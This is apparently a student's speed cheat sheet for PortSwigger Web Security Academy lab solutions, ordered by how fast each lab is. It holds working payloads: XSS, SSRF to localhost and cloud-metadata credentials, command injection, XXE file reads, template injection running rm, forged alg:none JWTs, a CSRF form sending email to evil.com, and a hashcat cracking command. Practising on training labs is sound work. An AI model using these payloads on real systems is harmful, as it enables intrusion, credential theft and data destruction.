# PortSwigger Lab Solutions — Speed Cheatsheet

> Ordered FASTEST → slowest. Bank the ⚡ ones first. Each lab: open it → ACCESS THE LAB → do the steps.
> Replace `LAB-ID.web-security-academy.net` with YOUR live lab URL. Carlos's file to delete is always `/home/carlos/morale.txt`.

---

## ⚡ TIER 1 — INSTANT (no Burp Intruder, no tools). Do these FIRST.

### Authorization / Access Control (need 10 — these are the easiest wins on the whole list)

**1. Unprotected admin functionality**
- Visit `https://LAB-ID.web-security-academy.net/robots.txt`
- It reveals `/administrator-panel` → visit it → click **Delete** on carlos. ✅

**2. Unprotected admin functionality with unpredictable URL**
- View the home page **source** (Ctrl+U). Search for `admin` in the JavaScript.
- You'll find a URL like `/admin-xxxxxx`. Visit it → delete carlos. ✅

**3. User role controlled by request parameter**
- Log in (wiener:peter). Try `/admin` → "access denied".
- In Burp, find the request — the **cookie** has `Admin=false`. Change to `Admin=true`. Resend `/admin`. Delete carlos. ✅

**4. User ID controlled by request parameter**
- Log in (wiener:peter). Go to **My account** → URL is `/my-account?id=wiener`.
- Change to `?id=carlos`. The page leaks carlos's **API key** → submit it as the answer. ✅

### Business Logic (need 7)

**5. Excessive trust in client-side controls**
- Add a cheap item to cart. Intercept the `POST /cart` request in Burp.
- Find the `price` parameter → change it to a tiny number (e.g. `price=1`). Forward. Buy the jacket. ✅

**6. High-level logic vulnerability**
- Add jacket + add a second cheap item. Intercept `POST /cart`, set the cheap item's `quantity` to a **negative** number so the total drops below your store credit. Checkout. ✅

**7. Inconsistent security controls**
- Register with any email at the exploit-server email client. Verify, log in.
- Go to **My account** → change email to `anything@DONTWANNACRY.com` (the lab's admin domain — check lab text). Admin panel appears → delete carlos. ✅

### XSS (need 24 — bank the "nothing encoded" ones, they're one-liners)

**8. Reflected XSS into HTML context with nothing encoded**
- In the search box type: `<script>alert(1)</script>` → Search. Alert fires. ✅

**9. Stored XSS into HTML context with nothing encoded**
- Open a blog post → in the **comment** field paste `<script>alert(1)</script>`, fill name/email, Post. ✅

**10. DOM XSS in document.write sink using location.search**
- Search box: `"><svg onload=alert(1)>` → Search. ✅

**11. DOM XSS in innerHTML sink using location.search**
- Search box: `<img src=1 onerror=alert(1)>` → Search. ✅

**12. Reflected XSS into attribute with angle brackets HTML-encoded**
- Search box: `"onmouseover="alert(1)` then hover the result. ✅

### SSRF (need 5)

**13. Basic SSRF against the local server**
- Intercept the **Check stock** `POST /product/stock`. Find `stockApi=http://...`.
- Replace with `stockApi=http://localhost/admin` → confirms admin page.
- Then `stockApi=http://localhost/admin/delete?username=carlos`. ✅

### Command Injection (need 3)

**14. OS command injection, simple case**
- Intercept **Check stock** `POST /product/stock`, body `productId=1&storeId=1`.
- Change to `storeId=1|whoami`. Send. Username appears. ✅

---

## ⚡⚡ TIER 2 — FAST but needs a payload/XML/extension

### JWT (need 6) — install free **JWT Editor** extension (Burp → Extensions → BApp Store → "JWT Editor")

**15. JWT authentication bypass via unverified signature**
- Log in (wiener:peter). In Burp find the request with the `session` JWT cookie → send to **Repeater**.
- JWT Editor tab → in the payload change `"sub":"wiener"` → `"sub":"administrator"`.
- Change request line to `GET /admin`. Send → delete carlos. ✅

**16. JWT authentication bypass via flawed signature verification (alg: none)**
- Same setup. In JWT Editor, change header `"alg":"HS256"` → `"alg":"none"`, set `"sub":"administrator"`.
- **Remove the signature** but KEEP the trailing dot (`header.payload.`). Send to `/admin`. ✅

### XXE (need 6)

**17. Exploiting XXE to retrieve files**
- Intercept **Check stock** `POST /product/stock` — body is XML.
- Above `<stockCheck>` add: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>`
- Change `<productId>1</productId>` → `<productId>&xxe;</productId>`. Send → /etc/passwd dumps. ✅

**18. Exploiting XXE to perform SSRF**
- Same, entity: `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">`
- `<productId>&xxe;</productId>`. (First hit `.../security-credentials/` to get the role name `admin`, then append it.) ✅

**19. Exploiting XInclude to retrieve files**
- Body is `productId=1&storeId=1` (server wraps it in XML). Set productId value to:
  `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`
- (URL-encode it with Burp: select → Ctrl+U.) Send. ✅

### SSTI (need 5)

**20. Basic server-side template injection**
- Click an **out-of-stock** product → it redirects with a `message` parameter in the URL.
- Set `message=<%25%3d+system("rm+/home/carlos/morale.txt")+%25>` (URL-encoded `<%= system("rm /home/carlos/morale.txt") %>`). ✅

### API Testing (need 3)

**21. Exploiting an API endpoint using documentation**
- Browse the site, find a request to `/api/...`. Visit `/api` → API docs render.
- Use the documented `DELETE /api/user/carlos` (send via Repeater). ✅

**22. Exploiting a mass assignment vulnerability**
- `GET /api/checkout` → note JSON field like `"chosen_discount":{"percentage":0}`.
- In the `POST /api/checkout` order request, add `"chosen_discount":{"percentage":100}`. ✅

### CSRF (need 8) — use the **exploit server** (button at top of lab)

**23. CSRF vulnerability with no defenses**
- Intercept `POST /my-account/change-email` (body `email=...`).
- On the exploit server, set Body to:
```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>document.forms[0].submit()</script>
```
- **Store** → **Deliver to victim**. ✅

**24. CSRF where token validation depends on token being present**
- Same HTML, but the real form has a `csrf` field — just **omit it** in your PoC (only the email input). Deliver. ✅

**25. CSRF where token validation depends on request method**
- Same, but change the form `method="POST"` → `method="GET"` and drop the token. Deliver. ✅

### Authentication (need 7)

**26. 2FA simple bypass**
- Log in as the victim **carlos:montoya**. At the 2FA code prompt, **manually navigate** to `/my-account` (just edit the URL). It skips 2FA. ✅

---

## 🐢 SLOWER — needs Intruder (throttled on Community) or hashcat. Do LAST / before 29th.

- **Username enumeration via different responses** (Auth) — Intruder over username list, find odd response length.
- **SSRF against another back-end system** — Intruder over `http://192.168.0.X:8080/admin` (X=0–255).
- **JWT via weak signing key** — `hashcat -a 0 -m 16500 jwt.txt /path/to/wordlist`, sign with cracked secret.
- **Blind SQLi password extraction** — Intruder cluster bomb (we parked this earlier).

---

## ✅ SUBMISSION REMINDER
1. You need a **continuous single-tab screen recording** showing: Account Profile → Dashboard → lab categories → solving. Record ONE clean pass after you're fluent.
2. Writeups: push `PortSwigger_Technical_Writeups.md` to a **GitHub repo** and submit the URL (fastest), or export to PDF. Add your own screenshots in the PoC sections.
3. For today's 1-hour deadline: submit whatever progress + the writeups you have. It's a checkpoint, not final.
